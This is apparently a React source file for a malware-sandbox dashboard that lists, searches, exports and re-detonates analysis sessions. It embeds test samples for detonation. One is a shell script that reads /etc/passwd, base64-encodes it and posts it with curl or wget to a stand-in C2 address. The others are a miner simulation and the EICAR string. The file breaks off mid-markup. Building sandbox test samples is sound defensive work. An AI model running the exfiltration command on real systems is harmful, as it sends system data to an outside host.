import React, { useState, useEffect, useCallback, useMemo } from 'react';
import { useNavigate } from 'react-router-dom';
import { Database, Search, Trash2, Download, Package, GitCompare, RefreshCw, X, AlertTriangle, Check, Layers } from 'lucide-react';
import { useTelemetryContext } from '../context/TelemetryContext';
import { IntelPivotDropdown } from '../components/common/IntelPivotDropdown';
import { downloadAuthenticatedUrl } from '../utils/authClient';

export interface VaultSessionEntry {
  session_id: string;
  created_at: number;
  created_at_iso: string;
  sample_name: string;
  sample_sha256: string;
  sample_md5: string;
  sample_size: number;
  os_profile: string;
  verdict_score: number;
  verdict_severity: string;
  verdict_confidence: number;
  detected_rat?: string;
  detected_signatures: string[];
  mitre_techniques: Array<{ id: string; name: string }>;
  ioc_summary: Record<string, any>;
  events_count: number;
  network_sinks_count: number;
  keyframes_count: number;
  tags?: string[];
  duration?: string;
  sample_type?: string;
  status_icon?: string;
}

export const VaultView: React.FC = () => {
  const navigate = useNavigate();
  const { rehydrateSession, switchSession, showToast, setShowDetonateModal, setStagedSampleFile } = useTelemetryContext();

  const [entries, setEntries] = useState<VaultSessionEntry[]>([]);
  const [loadingReDetonateId, setLoadingReDetonateId] = useState<string | null>(null);
  const [searchQuery, setSearchQuery] = useState('');
  const [debouncedQuery, setDebouncedQuery] = useState('');
  const [currentPage, setCurrentPage] = useState<number>(1);
  const [pageSize, setPageSize] = useState<number>(25);
  const [showFilterFlyout, setShowFilterFlyout] = useState(false);

  // 150ms search debounce
  useEffect(() => {
    const timer = setTimeout(() => {
      setDebouncedQuery(searchQuery);
    }, 150);
    return () => clearTimeout(timer);
  }, [searchQuery]);
  const [filterVerdicts, setFilterVerdicts] = useState<Record<string, boolean>>({
    Malicious: true,
    Suspicious: true,
    Clean: true,
  });
  const [filterEnvs, setFilterEnvs] = useState<Record<string, boolean>>({
    'Windows 10': true,
    'Windows 7': true,
    'Windows 11': true,
    'Ubuntu': true,
    'Alpine': true,
  });
  const [sortBy, setSortBy] = useState<'env' | 'verdict' | 'name' | 'duration' | null>(null);
  const [sortAsc, setSortAsc] = useState(false);

  // Selection & Batch Action State
  const [selectedSessionIds, setSelectedSessionIds] = useState<Set<string>>(new Set());

  // Deep IOC & Cross-Pivot Search State
  const [deepSearchResults, setDeepSearchResults] = useState<Array<{
    session_id: string;
    sample_name: string;
    sample_sha256: string;
    ioc_type: string;
    ioc_value: string;
    verdict_severity: string;
    verdict_score: number;
    created_at?: number;
    context?: string;
  }>>([]);
  const [isDeepSearching, setIsDeepSearching] = useState<boolean>(false);
  const [forceDeepSearch, setForceDeepSearch] = useState<boolean>(false);
  const [showDeleteConfirmModal, setShowDeleteConfirmModal] = useState<boolean>(false);
  const [sessionToDelete, setSessionToDelete] = useState<string | null>(null);
  const [isDeletingBatch, setIsDeletingBatch] = useState<boolean>(false);
  const [isExportingBatch, setIsExportingBatch] = useState<boolean>(false);
  const [showPruneModal, setShowPruneModal] = useState<boolean>(false);
  const [isPruning, setIsPruning] = useState<boolean>(false);
  const [pruneOptions, setPruneOptions] = useState<{
    cleanOnly: boolean;
    orphansOnly: boolean;
    olderThanDays: number | null;
  }>({
    cleanOnly: false,
    orphansOnly: true,
    olderThanDays: null,
  });

  // Reusable session fetching from vault.db
  const fetchSessions = useCallback(async () => {
    try {
      const res = await fetch('/api/v1/vault?limit=100');
      if (!res.ok) return;
      const data = await res.json().catch(() => ({ detail: `HTTP ${res.status}` }));
      if (!data || !Array.isArray(data.entries)) return;
      const loaded: VaultSessionEntry[] = data.entries.map((item: any) => {
        const rawEnv = (item.os_profile || '').toLowerCase();
        const formattedEnv = rawEnv.includes('ubuntu')
          ? 'Ubuntu 24.04 LTS'
          : rawEnv.includes('windows_7')
          ? 'Windows 7 Pro 32-bit'
          : rawEnv.includes('windows_11')
          ? 'Windows 11 Pro 64-bit'
          : rawEnv.includes('windows')
          ? 'Windows 10 Pro 64-bit'
          : 'Alpine Linux 3.19';

        const sName = item.sample_name || 'sample.bin';
        let sType = 'Binary Executable';
        let icon = '📄';
        if (sName.endsWith('.sh')) {
          sType = 'POSIX Shell Script';
          icon = '🐚';
        } else if (sName.endsWith('.exe')) {
          sType = 'PE32+ Executable x86-64';
          icon = '⚙️';
        } else if (sName.startsWith('http://') || sName.startsWith('https://')) {
          sType = 'URL Detonation';
          icon = '🌐';
        } else if (sName.endsWith('.com')) {
          sType = 'MS-DOS COM Executable';
          icon = '🧪';
        }

        const rawTs = typeof item.created_at === 'number'
          ? (item.created_at < 1e12 ? item.created_at * 1000 : item.created_at)
          : Date.now();
        const parsedDate = item.created_at_iso ? new Date(item.created_at_iso) : new Date(rawTs);
        const safeDate = Number.isNaN(parsedDate.getTime()) ? new Date() : parsedDate;

        return {
          session_id: item.session_id,
          created_at: safeDate.getTime(),
          created_at_iso: item.created_at_iso || safeDate.toLocaleDateString('en-GB', { day: '2-digit', month: 'short', year: 'numeric', hour: '2-digit', minute: '2-digit' }),
          sample_name: sName,
          sample_sha256: item.sample_sha256 || '0'.repeat(64),
          sample_md5: item.sample_md5 || '0'.repeat(32),
          sample_size: item.sample_size || 1024,
          os_profile: formattedEnv,
          verdict_score: item.verdict_score ?? 100,
          verdict_severity: item.verdict_severity || 'MALICIOUS',
          verdict_confidence: item.verdict_confidence || 1.0,
          detected_rat: item.detected_rat,
          detected_signatures: item.detected_signatures || [],
          mitre_techniques: item.mitre_techniques || [],
          ioc_summary: item.ioc_summary || {},
          events_count: item.events_count || 0,
          network_sinks_count: item.network_sinks_count || 0,
          keyframes_count: item.keyframes_count || 0,
          tags: item.detected_signatures?.length
            ? item.detected_signatures
            : item.mitre_techniques?.length
            ? item.mitre_techniques.map((m: any) => (typeof m === 'string' ? m : m.id))
            : ['telemetry-captured'],
          duration: '01:42',
          sample_type: sType,
          status_icon: icon,
        };
      });
      setEntries(loaded);
    } catch (err) {
      console.warn('Failed to fetch sessions from vault:', err);
    }
  }, []);

  useEffect(() => {
    fetchSessions();
  }, [fetchSessions]);

  // Modal Escape Key Listener
  useEffect(() => {
    const handleKeyDown = (e: KeyboardEvent) => {
      if (e.key === 'Escape') {
        setShowDeleteConfirmModal(false);
        setSessionToDelete(null);
        setShowPruneModal(false);
        setShowFilterFlyout(false);
      }
    };
    window.addEventListener('keydown', handleKeyDown);
    return () => window.removeEventListener('keydown', handleKeyDown);
  }, []);

  const handleRehydrate = async (entry: VaultSessionEntry) => {
    try {
      const res = await fetch(`/api/v1/vault/${entry.session_id}`);
      if (res.ok) {
        const data = await res.json().catch(() => ({ detail: `HTTP ${res.status}` }));
        rehydrateSession(data);
        navigate(`/sandbox?session=${entry.session_id}`);
        return;
      }
    } catch {
      // offline fallback
    }
    rehydrateSession({
      ...entry,
      full_bundle: {
        session_id: entry.session_id,
        sample_name: entry.sample_name,
        sample_sha256: entry.sample_sha256,
        events: [],
        network_sinks: [],
        verdict: {
          verdict: entry.verdict_severity,
          score: entry.verdict_score,
          confidence: entry.verdict_confidence,
          mitreTechniques: entry.mitre_techniques,
          detectedSignatures: entry.detected_signatures,
        },
      },
    });
    navigate(`/sandbox?session=${entry.session_id}`);
  };

  const handleExportVault = async () => {
    try {
      const res = await fetch('/api/v1/vault?limit=200');
      if (res.ok) {
        const data = await res.json().catch(() => ({ detail: `HTTP ${res.status}` }));
        const blob = new Blob([JSON.stringify(data, null, 2)], { type: 'application/json' });
        const url = URL.createObjectURL(blob);
        const a = document.createElement('a');
        a.href = url;
        a.download = `vault_export_${Date.now()}.json`;
        document.body.appendChild(a);
        a.click();
        document.body.removeChild(a);
        URL.revokeObjectURL(url);
        showToast('vault.db exported successfully');
        return;
      }
    } catch {
      // fallback
    }
    void downloadAuthenticatedUrl('/api/v1/vault?limit=200', `vault_export_${Date.now()}.json`);
  };

  const handleImportBundle = async (e: React.ChangeEvent<HTMLInputElement>) => {
    const file = e.target.files?.[0];
    if (!file) return;
    showToast(`Verifying & importing case bundle: ${file.name}...`);
    const formData = new FormData();
    formData.append('file', file);
    try {
      const res = await fetch('/api/v1/vault/import/bundle', {
        method: 'POST',
        body: formData,
      });
      const data = await res.json().catch(() => ({ detail: `HTTP ${res.status}` }));
      if (res.ok && data.success) {
        showToast(`✓ Case bundle verified (${data.files_extracted?.length || 0} files): ${data.session_id}`);
        await fetchSessions();
        if (data.session_id) {
          setSelectedSessionIds(new Set([data.session_id]));
        }
      } else {
        showToast(`✗ Import failed: ${data.detail || 'Integrity verification failed'}`);
      }
    } catch (err: any) {
      showToast(`✗ Upload error: ${err.message}`);
    } finally {
      e.target.value = '';
    }
  };

  // Selection handlers
  const handleToggleSelect = (e: React.MouseEvent, sessionId: string) => {
    e.stopPropagation();
    setSelectedSessionIds((prev) => {
      const next = new Set(prev);
      if (next.has(sessionId)) {
        next.delete(sessionId);
      } else {
        next.add(sessionId);
      }
      return next;
    });
  };

  const handleToggleSelectAll = () => {
    if (selectedSessionIds.size === filteredEntries.length && filteredEntries.length > 0) {
      setSelectedSessionIds(new Set());
    } else {
      setSelectedSessionIds(new Set(filteredEntries.map((e) => e.session_id)));
    }
  };

  const handleLaunchDifferential = () => {
    if (selectedSessionIds.size !== 2) return;
    const [idA, idB] = Array.from(selectedSessionIds);
    navigate(`/differential?session_a=${encodeURIComponent(idA)}&session_b=${encodeURIComponent(idB)}`);
  };

  const handleExportSingleBundle = async (e: React.MouseEvent, sessionId: string) => {
    e.stopPropagation();
    showToast(`Exporting case bundle for ${sessionId}...`);
    try {
      await downloadAuthenticatedUrl(
        `/api/v1/sessions/${encodeURIComponent(sessionId)}/export/bundle`,
        `${sessionId}.openware`
      );
      showToast(`✓ Exported case bundle: ${sessionId}.openware`);
    } catch (err: any) {
      showToast(`✗ Export failed: ${err?.message || 'Bundle export failed'}`);
    }
  };

  const handleExportSelectedBundles = async () => {
    if (selectedSessionIds.size === 0) return;
    setIsExportingBatch(true);
    showToast(`Packaging ${selectedSessionIds.size} session bundles into archive...`);
    const ids = Array.from(selectedSessionIds);
    try {
      const resp = await fetch('/api/v1/vault/batch_export', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ session_ids: ids }),
      });
      if (resp.ok) {
        const blob = await resp.blob();
        const url = URL.createObjectURL(blob);
        const a = document.createElement('a');
        a.href = url;
        a.download = `openware_vault_batch_${Date.now()}.zip`;
        document.body.appendChild(a);
        a.click();
        document.body.removeChild(a);
        URL.revokeObjectURL(url);
        showToast(`✓ Batch export completed: ${ids.length} bundle(s) downloaded`);
      } else {
        // Fallback authenticated individual downloads
        for (let i = 0; i < ids.length; i++) {
          const sid = ids[i];
          await downloadAuthenticatedUrl(
            `/api/v1/sessions/${encodeURIComponent(sid)}/export/bundle`,
            `${sid}.openware`
          );
          if (i < ids.length - 1) {
            await new Promise((r) => setTimeout(r, 200));
          }
        }
        showToast(`✓ Exported ${ids.length} bundle(s) successfully`);
      }
    } catch (err: any) {
      showToast(`✗ Batch export error: ${err.message}`);
    } finally {
      setIsExportingBatch(false);
    }
  };

  const handleReDetonate = async (e: React.MouseEvent, entry: VaultSessionEntry) => {
    e.stopPropagation();
    setLoadingReDetonateId(entry.session_id);
    showToast(`Carving archived sample for ${entry.sample_name}...`);
    try {
      let resp = await fetch(`/api/v1/vault/${entry.session_id}/sample`);
      if (!resp.ok) {
        resp = await fetch(`/api/v1/sessions/${entry.session_id}/sample`);
      }
      if (!resp.ok) {
        showToast(`✗ Cannot re-detonate: sample payload was purged from vault`);
        return;
      }
      const blob = await resp.blob();
      const file = new File([blob], entry.sample_name, { type: blob.type || 'application/octet-stream' });
      setStagedSampleFile(file);
      setShowDetonateModal(true);
      showToast(`✓ Pre-staged ${entry.sample_name} for re-detonation`);
    } catch (err: any) {
      showToast(`✗ Error staging sample: ${err.message}`);
    } finally {
      setLoadingReDetonateId(null);
    }
  };

  const handleDownloadSample = async (e: React.MouseEvent, sessionId: string, sampleName: string) => {
    e.stopPropagation();
    showToast(`Carving defanged sample for ${sessionId}...`);
    try {
      const resp = await fetch(`/api/v1/sessions/${sessionId}/sample`);
      if (!resp.ok) {
        showToast(`✗ Sample not found on disk (HTTP ${resp.status})`);
        return;
      }
      const blob = await resp.blob();
      const url = URL.createObjectURL(blob);
      const a = document.createElement('a');
      a.href = url;
      const cleanName = sampleName.endsWith('.malware') ? sampleName : `${sampleName}.malware`;
      a.download = cleanName;
      document.body.appendChild(a);
      a.click();
      document.body.removeChild(a);
      URL.revokeObjectURL(url);
      showToast(`✓ Downloaded defanged sample: ${cleanName}`);
    } catch (err: any) {
      showToast(`✗ Download failed: ${err.message}`);
    }
  };

  const handleDeleteSingleSession = (e: React.MouseEvent, sessionId: string) => {
    e.stopPropagation();
    setSessionToDelete(sessionId);
    setShowDeleteConfirmModal(true);
  };

  const handleConfirmDelete = async () => {
    setIsDeletingBatch(true);
    const idsToDelete = sessionToDelete ? [sessionToDelete] : Array.from(selectedSessionIds);
    try {
      const batchRes = await fetch('/api/v1/vault/batch/delete', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ session_ids: idsToDelete }),
      });
      if (batchRes.ok) {
        const data = await batchRes.json();
        showToast(`✓ Successfully deleted ${data.deleted_count} session(s) from vault`);
      } else {
        const results = await Promise.allSettled(
          idsToDelete.map((id) => fetch(`/api/v1/vault/${id}`, { method: 'DELETE' }))
        );
        const successCount = results.filter((r) => r.status === 'fulfilled' && (r.value as Response).ok).length;
        showToast(`✓ Successfully deleted ${successCount} session(s) from vault`);
      }
      setSelectedSessionIds((prev) => {
        const next = new Set(prev);
        idsToDelete.forEach((id) => next.delete(id));
        return next;
      });
      setSessionToDelete(null);
      setShowDeleteConfirmModal(false);
      await fetchSessions();
    } catch (err: any) {
      showToast(`✗ Failed deleting session(s): ${err.message}`);
    } finally {
      setIsDeletingBatch(false);
    }
  };

  const handleExecutePrune = async () => {
    setIsPruning(true);
    try {
      const res = await fetch('/api/v1/vault/prune', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          clean_only: pruneOptions.cleanOnly,
          orphans_only: pruneOptions.orphansOnly,
          older_than_days: pruneOptions.olderThanDays,
        }),
      });
      if (res.ok) {
        const data = await res.json().catch(() => ({ detail: `HTTP ${res.status}` }));
        showToast(`✓ Prune complete: removed ${data.pruned_sessions_count} session(s), ${data.pruned_orphans_count} orphan dir(s)`);
        setShowPruneModal(false);
        await fetchSessions();
      } else {
        showToast('✗ Prune operation failed on backend');
      }
    } catch (err: any) {
      showToast(`✗ Prune failed: ${err.message}`);
    } finally {
      setIsPruning(false);
    }
  };

  const handleCopy = (e: React.MouseEvent, text: string) => {
    e.stopPropagation();
    navigator.clipboard.writeText(text);
    showToast('Copied SHA-256 to clipboard');
  };

  const handleSort = (field: 'env' | 'verdict' | 'name' | 'duration') => {
    if (sortBy === field) {
      setSortAsc(!sortAsc);
    } else {
      setSortBy(field);
      setSortAsc(true);
    }
  };

  const filteredEntries = useMemo(() => {
    return entries
      .filter((entry) => {
        // Text search with debounce
        if (debouncedQuery.trim()) {
          const q = debouncedQuery.toLowerCase();
          const matchesName = entry.sample_name.toLowerCase().includes(q);
          const matchesSha = entry.sample_sha256.toLowerCase().includes(q);
          const matchesTags = entry.tags?.some((t) => t.toLowerCase().includes(q));
          if (!matchesName && !matchesSha && !matchesTags) return false;
        }

        // Verdict filter
        const isMal = entry.verdict_severity === 'MALICIOUS' || entry.verdict_score >= 70;
        const isSusp = entry.verdict_severity === 'SUSPICIOUS' || (entry.verdict_score >= 30 && entry.verdict_score < 70);
        const isCln = !isMal && !isSusp;

        if (isMal && !filterVerdicts.Malicious) return false;
        if (isSusp && !filterVerdicts.Suspicious) return false;
        if (isCln && !filterVerdicts.Clean) return false;

        // Environment filter
        const os = entry.os_profile.toLowerCase();
        if (os.includes('windows 10') && !filterEnvs['Windows 10']) return false;
        if (os.includes('windows 7') && !filterEnvs['Windows 7']) return false;
        if (os.includes('windows 11') && !filterEnvs['Windows 11']) return false;
        if (os.includes('ubuntu') && !filterEnvs['Ubuntu']) return false;
        if (os.includes('alpine') && !filterEnvs['Alpine']) return false;

        return true;
      })
      .sort((a, b) => {
        if (!sortBy) return 0;
        let cmp = 0;
        if (sortBy === 'env') cmp = a.os_profile.localeCompare(b.os_profile);
        else if (sortBy === 'verdict') cmp = b.verdict_score - a.verdict_score;
        else if (sortBy === 'name') cmp = a.sample_name.localeCompare(b.sample_name);
        else if (sortBy === 'duration') cmp = (a.duration || '').localeCompare(b.duration || '');
        return sortAsc ? cmp : -cmp;
      });
  }, [entries, debouncedQuery, filterVerdicts, filterEnvs, sortBy, sortAsc]);

  // True Pagination Metrics & Slices
  const totalFiltered = filteredEntries.length;
  const totalPages = Math.max(1, Math.ceil(totalFiltered / pageSize));
  const safeCurrentPage = Math.min(Math.max(1, currentPage), totalPages);

  // Auto-clamp page if filter narrows results
  useEffect(() => {
    if (currentPage > totalPages) {
      setCurrentPage(totalPages);
    }
  }, [totalPages, currentPage]);

  const paginatedEntries = useMemo(() => {
    const start = (safeCurrentPage - 1) * pageSize;
    return filteredEntries.slice(start, start + pageSize);
  }, [filteredEntries, safeCurrentPage, pageSize]);

  // Deep IOC & Cross-Pivot Search Query Effect
  useEffect(() => {
    const q = debouncedQuery.trim();
    if (q.length < 3) {
      setDeepSearchResults([]);
      setIsDeepSearching(false);
      return;
    }

    if (filteredEntries.length === 0 || forceDeepSearch) {
      let isCancelled = false;
      setIsDeepSearching(true);
      fetch(`/api/v1/vault/search?q=${encodeURIComponent(q)}&limit=50`)
        .then((res) => (res.ok ? res.json() : null))
        .then((data) => {
          if (!isCancelled && data) {
            setDeepSearchResults(data.matches || []);
          }
        })
        .catch((err) => {
          console.warn('Deep search error:', err);
        })
        .finally(() => {
          if (!isCancelled) setIsDeepSearching(false);
        });

      return () => {
        isCancelled = true;
      };
    } else {
      setDeepSearchResults([]);
      setIsDeepSearching(false);
    }
  }, [debouncedQuery, filteredEntries.length, forceDeepSearch]);

  const counts = useMemo(() => {
    let mal = 0, susp = 0, clean = 0;
    let win10 = 0, win7 = 0, win11 = 0, ubuntu = 0, alpine = 0;
    entries.forEach((e) => {
      if (e.verdict_severity === 'MALICIOUS' || e.verdict_score >= 70) mal++;
      else if (e.verdict_severity === 'SUSPICIOUS' || e.verdict_score >= 30) susp++;
      else clean++;

      const env = e.os_profile.toLowerCase();
      if (env.includes('10')) win10++;
      else if (env.includes('7')) win7++;
      else if (env.includes('11')) win11++;
      else if (env.includes('ubuntu')) ubuntu++;
      else if (env.includes('alpine')) alpine++;
    });
    return { mal, susp, clean, win10, win7, win11, ubuntu, alpine };
  }, [entries]);

  const quickDetonate = async (sampleType: 'stealer' | 'miner' | 'eicar', targetOs: string) => {
    let name = 'credential_stealer.sh';
    let mime = 'application/x-sh';
    let content = `#!/bin/sh\n# MalVim: Credential Stealer & Exfiltration\necho "[*] Scanning system for credentials..."\nPASSWD_EXCERPT=$(head -n 10 /etc/passwd | base64 | tr -d '\\n')\nSYS_INFO=$(uname -a)\necho "[*] Exfiltrating reconnaissance data to C2 gate..."\nif command -v curl >/dev/null 2>&1; then\n  curl -s -X POST -d "host=\${SYS_INFO}&data=\${PASSWD_EXCERPT}" http://192.168.100.2:8080/gate.php || true\nelif command -v wget >/dev/null 2>&1; then\n  wget -q -O- --post-data="host=\${SYS_INFO}&data=\${PASSWD_EXCERPT}" http://192.168.100.2:8080/gate.php || true\nfi\necho "exfil_success" > /tmp/.session_token\necho "[+] Exfiltration payload executed."\n`;

    if (sampleType === 'miner') {
      name = 'crypto_miner_sim.sh';
      content = `#!/bin/sh\n# MalVim: Cryptomining & High-CPU Worker (T1496 / T1071)\necho "[*] Initializing mining worker routine..."\ncat << 'EOF' > /tmp/xmrig_worker.sh\n#!/bin/sh\necho "[*] Connecting to pool: stratum+tcp://pool.supportxmr.com:3333"\nfor i in $(seq 1 15); do\n  echo "[$(date '+%H:%M:%S')] Submitting hash share #$i..."\n  sleep 0.4\ndone\nEOF\nchmod +x /tmp/xmrig_worker.sh\n/tmp/xmrig_worker.sh &\nwait\necho "[+] Mining simulation completed."\n`;
    } else if (sampleType === 'eicar') {
      name = 'eicar.com';
      mime = 'application/octet-stream';
      content = 'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*';
    }

    const blob = new Blob([content], { type: mime });
    const file = new File([blob], name, { type: mime });
    const formData = new FormData();
    formData.append('file', file);
    formData.append('os_profile', targetOs);
    formData.append('timeout_sec', '120');
    formData.append('enable_network', 'true');
    formData.append('ram_mb', targetOs.startsWith('windows') ? '4096' : '2048');
    formData.append('smp_cores', '2');

    showToast(`Launching ${name} in ${targetOs}...`);
    try {
      const res = await fetch('/api/v1/sessions/detonate', { method: 'POST', body: formData });
      if (res.ok) {
        const data = await res.json().catch(() => ({ detail: `HTTP ${res.status}` }));
        switchSession(
          data.session_id,
          {
            name,
            sizeBytes: blob.size,
            sha256: data.sha256 || 'calculating...',
            md5: data.md5 || 'calculating...',
            mimeType: mime,
            architecture: targetOs,
          },
          data.vnc_port,
          targetOs
        );
        navigate(`/sandbox?session=${data.session_id}`);
        return;
      }
    } catch {
      // Offline fallback
    }
    navigate('/sandbox');
  };

  const getThumbData = (entry: VaultSessionEntry) => {
    const isMal = entry.verdict_severity === 'MALICIOUS' || entry.verdict_score >= 70;
    const isSusp = entry.verdict_severity === 'SUSPICIOUS' || (entry.verdict_score >= 30 && entry.verdict_score < 70);
    const name = entry.sample_name.toLowerCase();

    if (name.includes('stealer')) {
      return {
        type: 'script',
        badge: 'Stealer',
        icon: '🐚',
        title: 'Credential Stealer Exfiltration',
        note: 'Reconnaissance and exfiltration of system credentials',
      };
    }
    if (name.includes('miner')) {
      return {
        type: 'script',
        badge: 'Miner',
        icon: '⛏️',
        title: 'Cryptominer Simulation',
        note: 'Outbound stratum pool beaconing to supportxmr.com',
      };
    }
    if (name.includes('eicar')) {
      return {
        type: 'ransom',
        badge: 'EICAR',
        icon: '🧪',
        title: 'EICAR Antivirus Test Pattern',
        note: 'Standard security validation test file',
      };
    }
    if (name.includes('url') || name.startsWith('http')) {
      return {
        type: 'phish',
        badge: 'URL',
        icon: '🌐',
        title: 'URL Detonation & Sink',
        note: 'Web traffic and HTTP sink analysis',
      };
    }
    if (name.endsWith('.sh')) {
      return {
        type: 'script',
        badge: 'Shell',
        icon: '🐚',
        title: entry.sample_name,
        note: 'POSIX shell script detonation profile',
      };
    }
    if (name.endsWith('.exe') || name.endsWith('.bin')) {
      return {
        type: isMal ? 'ransom' : isSusp ? 'phish' : 'clean',
        badge: isMal ? 'PE32+' : isSusp ? 'Native' : 'Clean',
        icon: isMal ? '☣️' : isSusp ? '⚙️' : '📄',
        title: entry.sample_name,
        note: isMal ? 'High-risk execution activity observed' : 'Standard execution pattern',
      };
    }
    return {
      type: isMal ? 'ransom' : isSusp ? 'script' : 'clean',
      badge: isMal ? 'ALERT' : isSusp ? 'SUSPECT' : 'CLEAN',
      icon: isMal ? '☣️' : isSusp ? '⚠️' : '📄',
      title: entry.sample_name,
      note: isMal ? 'Malicious indicators detected during detonation' : 'Benign execution profile',
    };
  };

  return (
    <div className="flex-1 flex flex-col h-full overflow-hidden bg-[#060b13] text-[#cfddec] p-6 lg:p-8 select-none">
      {/* Top Controls & Search Bar */}
      <div className="sub-header-bar flex items-center justify-between pb-4 border-b border-[#143554] mb-4 gap-4 flex-wrap">
        <div>
          <div className="flex items-center gap-3">
            <h2 className="text-xl font-bold text-white flex items-center gap-2">
              <span className="text-lg">🗄️</span>
              <span>LOCAL THREAT VAULT</span>
            </h2>
            <span style={{ fontFamily: 'var(--font-mono)', fontSize: '11px', color: '#2ecc71', background: 'rgba(46, 204, 113, 0.15)', border: '1px solid rgba(46, 204, 113, 0.3)', padding: '2px 8px', borderRadius: '4px' }}>
              SQLite 3.45 · vault.db
            </span>
          </div>
          <span style={{ fontSize: '11px', color: '#799ab8', fontFamily: 'var(--font-mono)' }}>
            {entries.length} Detonation{entries.length === 1 ? '' : 's'} Indexed · Air-Gapped Local Storage · Zero Cloud Leaks
          </span>
        </div>

        <div className="flex items-center gap-2">
          <button
            className="hbtn"
            style={{ background: 'rgba(0, 180, 216, 0.2)', color: '#00b4d8', fontWeight: 700, borderColor: '#00b4d8' }}
            onClick={() => navigate('/sandbox')}
          >
            📥 Import Sample
          </button>
          <label
            className="hbtn cursor-pointer flex items-center gap-1.5"
            style={{ background: 'rgba(56, 189, 248, 0.15)', color: '#38bdf8', borderColor: '#0284c7' }}
            title="Upload and verify signed .openware case bundle"
          >
            <span>📦 Import Case (.openware)</span>
            <input
              id="input-import-bundle"
              type="file"
              accept=".openware,.tar.gz"
              className="hidden"
              onChange={handleImportBundle}
            />
          </label>
          <button className="hbtn" onClick={handleExportVault}>
            💾 Export SQLite
          </button>
          <button
            className="hbtn"
            style={{ color: '#e67e22' }}
            onClick={() => setShowPruneModal(true)}
            title="Clean benign sessions or orphaned data"
          >
            🧹 Prune Vault
          </button>
        </div>

        {/* Search Input Box with Filter Funnel */}
        <div className="sub-search-box relative flex items-center">
          <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="#7899b8" strokeWidth="2" style={{ marginLeft: '10px' }}>
            <circle cx="11" cy="11" r="8"></circle>
            <line x1="21" y1="21" x2="16.65" y2="16.65"></line>
          </svg>
          <input
            type="text"
            id="sub-filter-input"
            value={searchQuery}
            onChange={(e) => setSearchQuery(e.target.value)}
            placeholder="Type hash, IP, domain, or IOC to search..."
            style={{ outline: 'none' }}
          />

          {/* 1-Click Deep Search Toggle & Status */}
          <button
            type="button"
            id="btn-toggle-deep-search"
            onClick={() => setForceDeepSearch(!forceDeepSearch)}
            className={`px-2 py-1 rounded text-[10px] font-mono font-bold mr-1.5 transition-all cursor-pointer flex items-center gap-1 shrink-0 ${
              forceDeepSearch || (filteredEntries.length === 0 && searchQuery.trim().length >= 3)
                ? 'bg-cyan-500/20 text-cyan-300 border border-cyan-500/50 shadow-[0_0_8px_rgba(6,182,212,0.3)]'
                : 'text-slate-400 hover:text-slate-200 hover:bg-slate-800 border border-slate-700/60'
            }`}
            title="Deep Indicator Search across historical Threat Vault database (/api/v1/vault/search)"
          >
            <span>{isDeepSearching ? '⏳' : '🔍'}</span>
            <span className="hidden sm:inline">Deep Search</span>
          </button>

          <div
            className={`filter-funnel-btn ${showFilterFlyout ? 'active' : ''}`}
            id="sub-funnel-toggle"
            onClick={() => setShowFilterFlyout(!showFilterFlyout)}
            title="Filter by OS / Verdict / Type"
          >
            <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2">
              <polygon points="22 3 2 3 10 12.46 10 19 14 21 14 12.46 22 3"></polygon>
            </svg>
          </div>

          {/* Filter Popover Flyout */}
          {showFilterFlyout && (
            <div className="sub-filter-flyout active" id="sub-filter-flyout">
              <div>
                <div className="filter-group-title">Threat Verdict</div>
                <div className="filter-option-row">
                  <label>
                    <input
                      type="checkbox"
                      className="flt-verdict"
                      checked={filterVerdicts.Malicious}
                      onChange={(e) => setFilterVerdicts({ ...filterVerdicts, Malicious: e.target.checked })}
                    />{' '}
                    Malicious activity
                  </label>
                  <span style={{ color: '#799ab8' }}>({counts.mal})</span>
                </div>
                <div className="filter-option-row">
                  <label>
                    <input
                      type="checkbox"
                      className="flt-verdict"
                      checked={filterVerdicts.Suspicious}
                      onChange={(e) => setFilterVerdicts({ ...filterVerdicts, Suspicious: e.target.checked })}
                    />{' '}
                    Suspicious activity
                  </label>
                  <span style={{ color: '#799ab8' }}>({counts.susp})</span>
                </div>
                <div className="filter-option-row">
                  <label>
                    <input
                      type="checkbox"
                      className="flt-verdict"
                      checked={filterVerdicts.Clean}
                      onChange={(e) => setFilterVerdicts({ ...filterVerdicts, Clean: e.target.checked })}
                    />{' '}
                    No threats detected
                  </label>
                  <span style={{ color: '#799ab8' }}>({counts.clean})</span>
                </div>
              </div>
              <div>
                <div className="filter-group-title">Environment</div>
                <div className="filter-option-row">
                  <label>
                    <input
                      type="checkbox"
                      className="flt-env"
                      checked={filterEnvs['Windows 10']}
                      onChange={(e) => setFilterEnvs({ ...filterEnvs, 'Windows 10': e.target.checked })}
                    />{' '}
                    Windows 10
                  </label>
                  <span style={{ color: '#799ab8' }}>({counts.win10})</span>
                </div>
                <div className="filter-option-row">
                  <label>
                    <input
                      type="checkbox"
                      className="flt-env"
                      checked={filterEnvs['Windows 7']}
                      onChange={(e) => setFilterEnvs({ ...filterEnvs, 'Windows 7': e.target.checked })}
                    />{' '}
                    Windows 7
                  </label>
                  <span style={{ color: '#799ab8' }}>({counts.win7})</span>
                </div>
                <div className="filter-option-row">
                  <label>
                    <input
                      type="checkbox"
                      className="flt-env"
                      checked={filterEnvs['Windows 11']}
                      onChange={(e) => setFilterEnvs({ ...filterEnvs, 'Windows 11': e.target.checked })}
                    />{' '}
                    Windows 11
                  </label>
                  <span style={{ color: '#799ab8' }}>({counts.win11})</span>
                </div>
                <div className="filter-option-row">
                  <label>
                    <input
                      type="checkbox"
                      className="flt-env"
                      checked={filterEnvs['Ubuntu']}
                      onChange={(e) => setFilterEnvs({ ...filterEnvs, Ubuntu: e.target.checked })}
                    />{' '}
                    Ubuntu Linux
                  </label>
                  <span style={{ color: '#799ab8' }}>({counts.ubuntu})</span>
                </div>
                <div className="filter-option-row">
                  <label>
                    <input
                      type="checkbox"
                      className="flt-env"
                      checked={filterEnvs['Alpine']}
                      onChange={(e) => setFilterEnvs({ ...filterEnvs, Alpine: e.target.checked })}
                    />{' '}
                    Alpine Linux
                  </label>
                  <span style={{ color: '#799ab8' }}>({counts.alpine})</span>
                </div>
              </div>
              <div className="sub-filter-flyout-footer">
